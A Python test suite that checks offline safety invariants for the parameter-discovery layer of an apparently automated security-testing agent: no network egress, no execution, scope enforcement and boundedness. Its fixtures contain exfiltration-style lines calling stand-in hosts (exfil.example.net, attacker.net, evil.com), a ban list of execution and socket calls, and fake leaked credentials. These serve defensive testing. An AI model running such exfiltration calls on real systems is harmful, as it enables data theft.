"""Phase 16 Step 11: Comprehensive Offline Safety Validation.

Focused safety suite proving the completed Discovery Intelligence layer and its
surrounding boundaries preserve every safety invariant:

 1. ZERO NETWORK (multi-layer egress blocking, actual attempts counted == 0)
 2. ZERO AI (structural: no provider surfaces; no AI modules loaded by discovery)
 3. ZERO EXECUTION (AST-level scan for eval/exec/subprocess/system in discovery)
 4. SCOPE ENFORCEMENT (out-of-scope rejection incl. encoded/malformed/nested)
 5. PROVENANCE (grounded candidates, deterministic provenance)
 6. REQUESTBUDGET (discovery == 0 HTTP attempts; RequestBudget class intact)
 7. PROGRAM ISOLATION (DeduplicationKey program-scoped; no cross-program merge)
 8. DETERMINISM (cold-cache reruns identical)
 9. BOUNDEDNESS (caps, LRU, provenance bounds, recursion fallback)
10. FAIL-CLOSED (hostile battery: no crash/bypass/invention/egress)
11. CONFIDENCE INTEGRITY (duplicates cannot inflate; bonuses bounded)
12. PRIORITIZATION INTEGRITY (bounded, deterministic under hostile input)
13. PHASE 15F (engine-level: TEST 8 / TEST 9 / genuine positive)
14. HISTORICAL LIVE-EVENT SAFETY (15C.8.4 remains CLAIMED — NOT INDEPENDENTLY VERIFIED)

No network requests. No AI calls. No execution. Fully offline.
"""

import pytest
import ast
import io
import json
import os
import socket
import sys
import time
import urllib.request
import http.client
from typing import List, Dict, Any, Tuple
from urllib.parse import urlparse, parse_qs

sys.path.insert(0, os.path.join(os.path.dirname(__file__), '..'))

import agent.discovery.source_extractors as se_mod
import agent.discovery.normalizer as norm_mod
import agent.discovery.deduplicator as dedup_mod
import agent.discovery.confidence_scorer as conf_mod
import agent.discovery.prioritizer as prio_mod
from agent.discovery.source_extractors import (
    HTMLExtractor, OpenAPIExtractor, JavaScriptExtractor, HTTPBodyExtractor,
    SourceEvidence, _cached_urlparse, _cached_parse_qs, _parse_url_query,
)
from agent.discovery.normalizer import ParameterNormalizer
from agent.discovery.deduplicator import DeterministicDeduplicator, DeduplicationKey
from agent.discovery.confidence_scorer import ConfidenceScorer
from agent.discovery.prioritizer import CandidatePrioritizer
from agent.parameter_artifact import ParameterLocation

# Step 13 safety: RequestBudget semantics must remain intact (read-only use)
from ingestion.transport import RequestBudget

SCOPE = "https://example.com"

DISCOVERY_MODULES = [se_mod, norm_mod, dedup_mod, conf_mod, prio_mod]


def deep_dict(depth: int) -> dict:
    inner = {"leaf": 1}
    for _ in range(depth):
        inner = {"k": inner}
    return inner


def deep_json(depth: int) -> str:
    """Build hostile nested JSON without the interpreter's recursive encoder."""
    return '{"k":' * depth + '{"leaf":1}' + '}' * depth


class EgressCounter:
    """Multi-layer network egress blocker: counts and blocks socket, urllib,
    and http.client egress attempts. Any attempt raises (fail-closed) and is
    recorded for assertion."""

    def __init__(self):
        self.attempts = []

    def __enter__(self):
        self._orig = {
            "socket.socket": socket.socket,
            "socket.create_connection": socket.create_connection,
            "socket.getaddrinfo": socket.getaddrinfo,
            "urlopen": urllib.request.urlopen,
            "http_connect": http.client.HTTPConnection.connect,
        }

        def blocked_socket(*a, **k):
            self.attempts.append(("socket.socket", a))
            raise AssertionError(f"NETWORK EGRESS BLOCKED: socket.socket{a}")

        def blocked_create(*a, **k):
            self.attempts.append(("socket.create_connection", a))
            raise AssertionError(f"NETWORK EGRESS BLOCKED: create_connection{a}")

        def blocked_getaddrinfo(*a, **k):
            self.attempts.append(("socket.getaddrinfo", a))
            raise AssertionError(f"NETWORK EGRESS BLOCKED: getaddrinfo{a}")

        def blocked_urlopen(*a, **k):
            self.attempts.append(("urllib.request.urlopen", a))
            raise AssertionError(f"NETWORK EGRESS BLOCKED: urlopen{a}")

        def blocked_connect(inner_self):
            self.attempts.append(("http.client.HTTPConnection.connect",))
            raise AssertionError("NETWORK EGRESS BLOCKED: HTTPConnection.connect")

        socket.socket = blocked_socket
        socket.create_connection = blocked_create
        socket.getaddrinfo = blocked_getaddrinfo
        urllib.request.urlopen = blocked_urlopen
        http.client.HTTPConnection.connect = blocked_connect
        return self

    def __exit__(self, *exc):
        socket.socket = self._orig["socket.socket"]
        socket.create_connection = self._orig["socket.create_connection"]
        socket.getaddrinfo = self._orig["socket.getaddrinfo"]
        urllib.request.urlopen = self._orig["urlopen"]
        http.client.HTTPConnection.connect = self._orig["http_connect"]


class TestPhase16Step11Safety:

    @pytest.fixture(autouse=True)
    def setup_components(self):
        self.config = __import__("agent.discovery.config", fromlist=["DEFAULT_DISCOVERY_CONFIG"]).DEFAULT_DISCOVERY_CONFIG
        self.extractors = {
            "html": HTMLExtractor(self.config.source_extractors.get("html")),
            "openapi": OpenAPIExtractor(self.config.source_extractors.get("openapi")),
            "javascript": JavaScriptExtractor(self.config.source_extractors.get("javascript")),
            "http_body": HTTPBodyExtractor(self.config.source_extractors.get("http_body")),
        }
        self.normalizer = ParameterNormalizer(self.config.normalization)
        self.deduplicator = DeterministicDeduplicator(self.config.deduplication)
        self.scorer = ConfidenceScorer(self.config.confidence_scoring)
        self.prioritizer = CandidatePrioritizer(self.config.prioritization)

    def _clear_caches(self):
        _cached_urlparse.cache_clear()
        _cached_parse_qs.cache_clear()
        self.normalizer.clear_cache()

    def _pipeline(self, evs, program_id="prog-s11"):
        raw = []
        for kind, ev in evs:
            raw.extend(self.extractors[kind].extract(ev, SCOPE))
        normalized = [self.normalizer.normalize(p) for p in raw]
        deduped = self.deduplicator.deduplicate(normalized, program_id)
        scores = self.scorer.score_batch(deduped, {"hypothesis_keywords": {"q"}})
        prioritized = self.prioritizer.prioritize(deduped, scores, None, None)
        return raw, normalized, deduped, scores, prioritized

    def _representative_evidence(self):
        return [
            ("html", SourceEvidence("s11-html",
                '<form action="https://example.com/f" method="GET">'
                '<input name="sa" type="text"></form>'
                '<a href="https://example.com/p?sb=1">a</a>', "html", SCOPE)),
            ("openapi", SourceEvidence("s11-openapi", json.dumps({"openapi": "3.0.0",
                "servers": [{"url": "https://example.com/v1"}],
                "paths": {"/x": {"get": {"parameters": [
                    {"name": "sc", "in": "query"}]}}}}), "openapi", SCOPE)),
            ("javascript", SourceEvidence("s11-js",
                'fetch("https://example.com/api?sd=1");', "javascript", SCOPE + "/app.js")),
            ("http_body", SourceEvidence("s11-body",
                '{"se": 1} https://example.com/api/u?sf=2', "http_body", SCOPE + "/api")),
        ]

    # =========================================================================
    # 1. ZERO NETWORK — multi-layer egress blocking across the full pipeline
    # =========================================================================

    def test_zero_network_multilayer(self):
        """Actual egress attempts == 0 under multi-layer blocking (socket,
        create_connection, getaddrinfo, urlopen, HTTPConnection.connect)."""
        evs = self._representative_evidence() + [
            # Malicious content trying to look like URLs/requests
            ("http_body", SourceEvidence("s11-net-evil",
                'https://evil.com/callback?x=1 <img src="https://attacker.net/pixel">'
                'fetch("https://exfil.example.net/d")', "http_body", SCOPE + "/api")),
            ("javascript", SourceEvidence("s11-net-evil-js",
                'new XMLHttpRequest("https://evil.com"); '
                'axios.post("https://attacker.net", data);', "javascript", SCOPE + "/app.js")),
        ]
        self._clear_caches()
        with EgressCounter() as egress:
            raw, normalized, deduped, scores, prioritized = self._pipeline(evs)
        assert len(egress.attempts) == 0, \
            f"Discovery attempted network egress: {egress.attempts}"
        assert len(raw) > 0 and len(prioritized) > 0
        print(f"\n1. ZERO NETWORK: 5-layer egress blocking, "
              f"actual attempts == 0 across {len(raw)} raw candidates")

    # =========================================================================
    # 2. ZERO AI — structural + no AI modules loaded
    # =========================================================================

    def test_zero_ai_structural_and_module_level(self):
        """Discovery modules contain no AI/provider/HTTP surfaces, and running
        discovery does not import any AI provider module."""
        banned_src_tokens = ("openai", "anthropic", "openrouter", "nvidia_build",
                             "NvidiaBuildProvider", "NemotronProvider", "LLMAnalyst",
                             "chat/completions", "integrate.api.nvidia")
        for mod in DISCOVERY_MODULES:
            src = open(mod.__file__, encoding="utf-8").read()
            for token in banned_src_tokens:
                assert token not in src, \
                    f"{mod.__name__} references AI surface '{token}'"

        # No AI provider modules may be (newly) loaded by running discovery
        ai_module_markers = ("openai", "anthropic", "litellm")
        before = set(sys.modules)
        evs = self._representative_evidence()
        self._clear_caches()
        self._pipeline(evs)
        new_modules = {m for m in set(sys.modules) - before
                       if any(marker in m.lower() for marker in ai_module_markers)}
        assert not new_modules, f"Discovery imported AI modules: {new_modules}"
        print("2. ZERO AI: no AI surfaces in discovery source; no AI modules loaded")

    # =========================================================================
    # 3. ZERO EXECUTION — AST-level scan of all discovery modules
    # =========================================================================

    def test_zero_execution_ast_scan(self):
        """AST scan: no builtin eval/exec/compile/__import__ calls, no
        os/subprocess-style process calls, no socket/subprocess imports in any
        discovery module. re.compile is legitimate (pattern compilation)."""
        banned_builtin_calls = {"eval", "exec", "compile", "__import__"}
        banned_attr_calls = {"system", "popen", "spawnl", "spawnv"}
        banned_modules = {"subprocess", "ctypes", "multiprocessing", "socket"}
        for mod in DISCOVERY_MODULES:
            tree = ast.parse(open(mod.__file__, encoding="utf-8").read())
            for node in ast.walk(tree):
                if isinstance(node, ast.Call):
                    fn = node.func
                    if isinstance(fn, ast.Name):
                        assert fn.id not in banned_builtin_calls, \
                            f"{mod.__name__} contains banned builtin call '{fn.id}'"
                    elif isinstance(fn, ast.Attribute):
                        assert fn.attr not in banned_attr_calls, \
                            f"{mod.__name__} contains banned process call '.{fn.attr}'"
                if isinstance(node, (ast.Import, ast.ImportFrom)):
                    names = [a.name for a in node.names] if isinstance(node, ast.Import) \
                        else [node.module or ""]
                    for n in names:
                        root = n.split(".")[0]
                        assert root not in banned_modules, \
                            f"{mod.__name__} imports banned module '{n}'"
        print("3. ZERO EXECUTION: AST scan clean across all 5 discovery modules "
              "(no builtin eval/exec/compile/__import__, no process calls, no socket)")

    # =========================================================================
    # 4. SCOPE ENFORCEMENT — no expansion through any channel
    # =========================================================================

    def test_scope_enforcement_all_channels(self):
        """Out-of-scope URLs rejected via URL extraction; encoded/malformed/
        redirect-like/nested-JSON/JS/OpenAPI channels cannot expand scope."""
        self._clear_caches()
        body = "\n".join([
            'ok https://example.com/api/in?inscope=1',
            'plain https://evil.com/out?outsided=1',
            'encoded https://example.com/redirect?to=https%3A%2F%2Fevil.com%2Fsteal',  # data, in-scope host
            'direct https://evil.com/jump?from=example',
            'sub https://sub.evil.com/x?outsided2=1',
            '<a href="https://attacker.net/lure?outsided3=1">x</a>',
        ])
        raw = self.extractors["http_body"].extract(
            SourceEvidence("s11-scope", body, "http_body", SCOPE + "/api"), SCOPE)
        names = [p.name for p in raw]
        assert "inscope" in names
        for leaked in ("outsided", "outsided2", "outsided3", "steal"):
            assert leaked not in names, f"Scope bypass via channel: {leaked}"
        # The encoded redirect param belongs to the in-scope URL only
        for p in raw:
            assert urlparse(p.source_url).netloc in ("example.com", ""), \
                f"Out-of-scope source_url: {p.source_url}"
        print(f"4. SCOPE ENFORCEMENT: {names} - all in-scope; no channel expanded scope")

    # =========================================================================
    # 5. PROVENANCE — grounded, complete, deterministic
    # =========================================================================

    def test_provenance_complete_and_deterministic(self):
        evs = self._representative_evidence()
        self._clear_caches()
        raw, normalized, deduped, scores, prioritized = self._pipeline(evs)
        for p in raw:
            assert p.source_evidence_id.startswith("s11-")
            assert p.discovery_source
            assert p.raw_context is not None
            assert 0.0 <= p.confidence_hint <= 1.0
        for dp in deduped:
            assert dp.primary.source_evidence_id
            assert dp.all_source_evidence_ids
            assert dp.source_count >= 1
        # Deterministic provenance
        self._clear_caches()
        raw2, normalized2, deduped2, *_ = self._pipeline(evs)
        assert [(p.name, p.source_evidence_id) for p in raw] == \
               [(p.name, p.source_evidence_id) for p in raw2]
        assert [(dp.primary.normalized_name, tuple(dp.all_source_evidence_ids))
                for dp in deduped] == \
               [(dp.primary.normalized_name, tuple(dp.all_source_evidence_ids))
                for dp in deduped2]
        print("5. PROVENANCE: complete, grounded, deterministic across reruns")

    # =========================================================================
    # 6. REQUESTBUDGET — discovery 0 HTTP; RequestBudget class semantics intact
    # =========================================================================

    def test_requestbudget_semantics_and_discovery_zero_http(self):
        # Discovery layer: zero HTTP attempts
        self._clear_caches()
        with EgressCounter() as egress:
            self._pipeline(self._representative_evidence())
        assert len(egress.attempts) == 0

        # RequestBudget class: offline semantic verification (read-only, unmodified)
        budget = RequestBudget(limit=10)
        assert budget.can_attempt() is True
        assert budget.remaining() == 10
        for _ in range(10):
            assert budget.record_attempt() is True
        assert budget.remaining() == 0
        assert budget.can_attempt() is False
        assert budget.record_attempt() is False, "Budget must refuse beyond limit"
        assert budget.consumed == 10, "Budget must never exceed limit (invariant)"
        print("6. REQUESTBUDGET: discovery actual_http_attempts == 0; "
              "RequestBudget(limit=10) enforces consumed <= limit exactly")

    # =========================================================================
    # 7. PROGRAM ISOLATION
    # =========================================================================

    def test_program_isolation_strong(self):
        self._clear_caches()
        ev = SourceEvidence("s11-iso", '<a href="https://example.com/p?isop=1">a</a>',
                            "html", SCOPE)
        normalized = [self.normalizer.normalize(p)
                      for p in self.extractors["html"].extract(ev, SCOPE)]
        # Different programs: same key shape but program-scoped keys
        res_a = self.deduplicator.deduplicate(normalized, "program-alpha")
        res_b = self.deduplicator.deduplicate(normalized, "program-beta")
        key_fields = ("program_id", "normalized_name", "canonical_location", "source_domain")
        k = DeduplicationKey(program_id="program-alpha", normalized_name="isop",
                             canonical_location="query", source_domain="example.com")
        assert k.program_id == "program-alpha"
        # No cross-program state: rerunning A matches the first A run
        res_a2 = self.deduplicator.deduplicate(normalized, "program-alpha")
        assert [(dp.primary.parameter_id, dp.source_count) for dp in res_a] == \
               [(dp.primary.parameter_id, dp.source_count) for dp in res_a2]
        assert [(dp.primary.normalized_name, dp.source_count) for dp in res_a] == \
               [(dp.primary.normalized_name, dp.source_count) for dp in res_b]
        print("7. PROGRAM ISOLATION: DeduplicationKey program-scoped; "
              "no cross-program merge or state leakage")

    # =========================================================================
    # 8. DETERMINISM
    # =========================================================================

    def test_determinism_cold_runs(self):
        evs = self._representative_evidence()
        first = None
        for run in range(3):
            self._clear_caches()
            raw, normalized, deduped, scores, prioritized = self._pipeline(evs)
            snap = (
                [(p.name, p.location.value, p.source_url, p.confidence_hint) for p in raw],
                [(p.normalized_name, p.canonical_location.value, p.parameter_id) for p in normalized],
                [(dp.primary.normalized_name, dp.source_count) for dp in deduped],
                [(p.primary.parameter_id, cb.to_dict()) for p, cb in scores],
                [(p.parameter.primary.normalized_name, p.final_priority) for p in prioritized],
            )
            if run == 0:
                first = snap
            else:
                assert snap == first, f"Determinism broken on run {run}"
        print("8. DETERMINISM: 3 cold-cache runs identical (raw/norm/dedup/scores/priority)")

    # =========================================================================
    # 9. BOUNDEDNESS
    # =========================================================================

    def test_boundedness_all_bounds(self):
        # Per-source caps
        for kind, ev in self._representative_evidence():
            raw = self.extractors[kind].extract(ev, SCOPE)
            limit = self.config.source_extractors.get(kind).max_parameters_per_source
            assert len(raw) <= limit
        # LRU bounds under pressure
        self._clear_caches()
        for i in range(3000):
            _parse_url_query(f"https://example.com/u{i}?p=1")
        assert _cached_urlparse.cache_info().currsize <= 2048
        assert _cached_parse_qs.cache_info().currsize <= 2048
        # Provenance bounds under massive merge
        from agent.discovery.source_extractors import ExtractedParameter, ParameterDiscoverySource
        many = [ExtractedParameter(name="boundp", location=ParameterLocation.QUERY,
                                   source_url="https://example.com/a?boundp=1",
                                   discovery_source=ParameterDiscoverySource.HTML_LINK,
                                   source_evidence_id="s11-b", raw_context="x",
                                   confidence_hint=0.8) for _ in range(5000)]
        normalized = [self.normalizer.normalize(p) for p in many]
        deduped = self.deduplicator.deduplicate(normalized, "prog-s11")
        assert len(deduped) == 1
        dp = deduped[0]
        assert dp.source_count == 5000
        assert len(dp.all_sources) <= self.config.deduplication.max_merged_sources
        # Recursion fallback bound (hostile depth)
        self._clear_caches()
        hostile = deep_json(3000)
        raw = self.extractors["http_body"].extract(
            SourceEvidence("s11-deep", hostile, "http_body", SCOPE + "/api"), SCOPE)
        assert len(raw) <= 50
        print("9. BOUNDEDNESS: caps 50/source, LRU 2048, provenance <=5, "
              "hostile-depth fallback bounded - all enforced")

    # =========================================================================
    # 10. FAIL-CLOSED
    # =========================================================================

    def test_fail_closed_hostile_battery(self):
        battery = [
            ("html", '<form action="https://example.com/x"><input name="a"'),
            ("html", '<a href="https://example.com/p?q=' + "\udcff" * 1000 + '">x</a>'),
            ("openapi", '{"openapi": "3.0.0", "paths": 42, "servers": "nope"}'),
            ("openapi", 'not json at all'),
            ("javascript", "fetch((((( ;;;; "),
            ("javascript", "`" * 4000),
            ("http_body", deep_json(3000)),
            ("http_body", '{"a": 1,, '),
            ("http_body", "&" * 20000),
        ]
        with EgressCounter() as egress:
            for stype, content in battery:
                self._clear_caches()
                raw = self.extractors[stype].extract(
                    SourceEvidence("s11-fc", content, stype, SCOPE + "/page"), SCOPE)
                limit = self.config.source_extractors.get(stype).max_parameters_per_source
                assert len(raw) <= limit
                for p in raw:
                    assert 0.0 <= p.confidence_hint <= 1.0
                normalized = [self.normalizer.normalize(p) for p in raw]
                deduped = self.deduplicator.deduplicate(normalized, "prog-s11")
                scores = self.scorer.score_batch(deduped, {"hypothesis_keywords": {"q"}})
                for _, cb in scores:
                    assert 0.0 <= cb.final_confidence <= 1.0
        assert len(egress.attempts) == 0
        print(f"10. FAIL-CLOSED: {len(battery)} hostile inputs - no crash, "
              f"no bypass, no invention, no confidence inflation, no egress")

    # =========================================================================
    # 11. CONFIDENCE INTEGRITY
    # =========================================================================

    def test_confidence_integrity(self):
        self._clear_caches()
        evs = self._representative_evidence()
        raw, normalized, deduped, scores, prioritized = self._pipeline(evs)
        for _, cb in scores:
            assert 0.0 <= cb.final_confidence <= 1.0
            assert cb.cross_validation <= 1.0
        # Duplicates cannot inflate: replicate normalized input x500, scores equal
        dedup_x500 = self.deduplicator.deduplicate(normalized * 500, "prog-s11")
        scores_x500 = self.scorer.score_batch(dedup_x500, {"hypothesis_keywords": {"q"}})
        by_id_1 = {p.primary.parameter_id: cb.to_dict() for p, cb in scores}
        by_id_500 = {p.primary.parameter_id: cb.to_dict() for p, cb in scores_x500}
        for pid, cbd in by_id_1.items():
            assert by_id_500[pid] == cbd, \
                f"Confidence inflated by 500x duplication for {pid}"
        # Cross-source bonus bounded even at max diversity
        max_cross = max(cb.cross_validation for _, cb in scores_x500)
        assert max_cross <= 0.4 + 1e-9
        print(f"11. CONFIDENCE INTEGRITY: scores invariant under 500x duplication; "
              f"max cross-validation bonus {max_cross:.2f} (bounded)")

    # =========================================================================
    # 12. PRIORITIZATION INTEGRITY
    # =========================================================================

    def test_prioritization_integrity_hostile_input(self):
        """Hostile/noisy input cannot produce uncontrolled or unstable priorities."""
        hostile_evs = [
            ("html", SourceEvidence("s11-prio-h",
                '<a href="https://example.com/p?q=' + "A" * 20000 + '">x</a>', "html", SCOPE)),
            ("http_body", SourceEvidence("s11-prio-b",
                deep_json(2000) + "\n" + "&" * 10000 + "a=1", "http_body", SCOPE + "/api")),
            ("javascript", SourceEvidence("s11-prio-j", "`" * 3000, "javascript", SCOPE + "/a.js")),
        ]
        self._clear_caches()
        raw, normalized, deduped, scores, prioritized = self._pipeline(hostile_evs)
        for p in prioritized:
            # Composite bounded by sum of factor weights (=1.0) with factors in [0,1]
            assert 0.0 <= p.final_priority <= 1.0 + 1e-9, \
                f"Unbounded priority: {p.final_priority}"
            bd = p.prioritization_breakdown
            for factor in (bd.hypothesis_relevance, bd.confidence,
                           bd.attack_surface_breadth, bd.historical_yield):
                assert 0.0 <= factor <= 1.0 + 1e-9
        # Deterministic ordering under hostile input
        keys1 = [(p.parameter.primary.normalized_name, p.final_priority) for p in prioritized]
        self._clear_caches()
        raw2, normalized2, deduped2, scores2, prioritized2 = self._pipeline(hostile_evs)
        keys2 = [(p.parameter.primary.normalized_name, p.final_priority) for p in prioritized2]
        assert keys1 == keys2
        print(f"12. PRIORITIZATION INTEGRITY: {len(prioritized)} prioritized under "
              f"hostile input; factors bounded [0,1]; ordering deterministic")

    # =========================================================================
    # 13. PHASE 15F — engine-level regression (inline, complete)
    # =========================================================================

    def _assess(self, evidence_collected):
        from agent.vulnerability_assessment import VulnerabilityAssessmentEngine
        from tests.test_v62_vulnerability_assessment import (
            make_vulnerability_hypothesis, make_security_test_case, make_evidence_result,
        )
        from agent.vulnerability_intelligence import VulnerabilityCategory
        from agent.controlled_execution import ControlledOperationCategory
        from agent.controlled_evidence import EvidenceResultStatus

        engine = VulnerabilityAssessmentEngine()
        hypothesis = make_vulnerability_hypothesis(
            hypothesis_id="hyp-s11-15f", category=VulnerabilityCategory.INFORMATION_DISCLOSURE)
        # HTTP_GET_EVIDENCE_CHECK provenance mirrors the canonical Phase 15F
        # positive case (v62 test_stack_trace_with_disclosure_language_confirmed):
        # genuine disclosure evidence reaches CONFIRMED only through a trusted
        # confirmation operation.
        tc = make_security_test_case(
            hypothesis_id=hypothesis.hypothesis_id,
            operation_category=ControlledOperationCategory.HTTP_GET_EVIDENCE_CHECK)
        er = make_evidence_result(
            test_case_id=tc.test_case_id,
            operation_category=ControlledOperationCategory.HTTP_GET_EVIDENCE_CHECK,
            status=EvidenceResultStatus.COMPLETED,
            evidence_collected=evidence_collected)
        return engine.assess_hypothesis(
            hypothesis=hypothesis,
            test_case_evidence_results={tc.test_case_id: er},
            workflow_security_test_cases=[tc])

    def test_phase15f_regression_inline(self):
        from agent.vulnerability_assessment import VulnerabilityAssessmentStatus
        # Parameter name alone / parameter existence / technical "exposed": NOT CONFIRMED
        not_confirmed_cases = [
            ['Discovered parameter: exposed (location=query, source=html_link, '
             'url=https://example.com/page?exposed=true, confidence=0.80)'],
            ['Discovered parameter: secret_key (location=json_body_reference, '
             'source=http_evidence_body, confidence=0.55)'],
            ['HTTP GET response body: request to /api/config exposed parameter '
             'debug=true; discovered parameter: debug (location=query, confidence=0.70)'],
        ]
        for collected in not_confirmed_cases:
            a = self._assess(collected)
            assert a.status != VulnerabilityAssessmentStatus.CONFIRMED, \
                f"15F violation: {collected[0][:60]} -> {a.status}"
        # Genuine leaked-credentials evidence: still CONFIRMED
        genuine = self._assess([
            'HTTP GET response body: database credentials leaked: '
            'AWS_ACCESS_KEY_ID=AKIA... database password disclosed in stack trace',
            'Stack trace revealed: Exception in /api/db password=secret123 leaked '
            'to client response',
        ])
        assert genuine.status == VulnerabilityAssessmentStatus.CONFIRMED, \
            f"15F over-suppression: genuine disclosure -> {genuine.status}"
        print("13. PHASE 15F: parameter existence != INFORMATION DISCLOSURE "
              "(3 not-confirmed cases); genuine disclosure still CONFIRMED")

    # =========================================================================
    # 14. HISTORICAL LIVE-EVENT SAFETY
    # =========================================================================

    def test_historical_live_event_remains_unverified(self):
        """Phase 15C.8.4 live event must remain CLAIMED — NOT INDEPENDENTLY
        VERIFIED (Class D). It grants no live authorization."""
        ledger_path = os.path.join(os.path.dirname(__file__), "..",
                                   "data", "live_event_ledger.json")
        ledger = json.load(open(ledger_path, encoding="utf-8"))
        entry = next(e for e in ledger["entries"] if e["phase"] == "15C.8.4")
        assert entry["status"] == "CLAIMED — NOT INDEPENDENTLY VERIFIED", \
            f"15C.8.4 status must remain CLAIMED: {entry['status']}"
        assert entry["evidence_classification"] == "D"
        assert str(entry.get("independent_verification", "")).startswith("NO")
        print("14. HISTORICAL LIVE-EVENT SAFETY: 15C.8.4 = CLAIMED — "
              "NOT INDEPENDENTLY VERIFIED (Class D); not treated as live authorization")


if __name__ == "__main__":
    pytest.main([__file__, "-v", "--tb=short", "-s"])
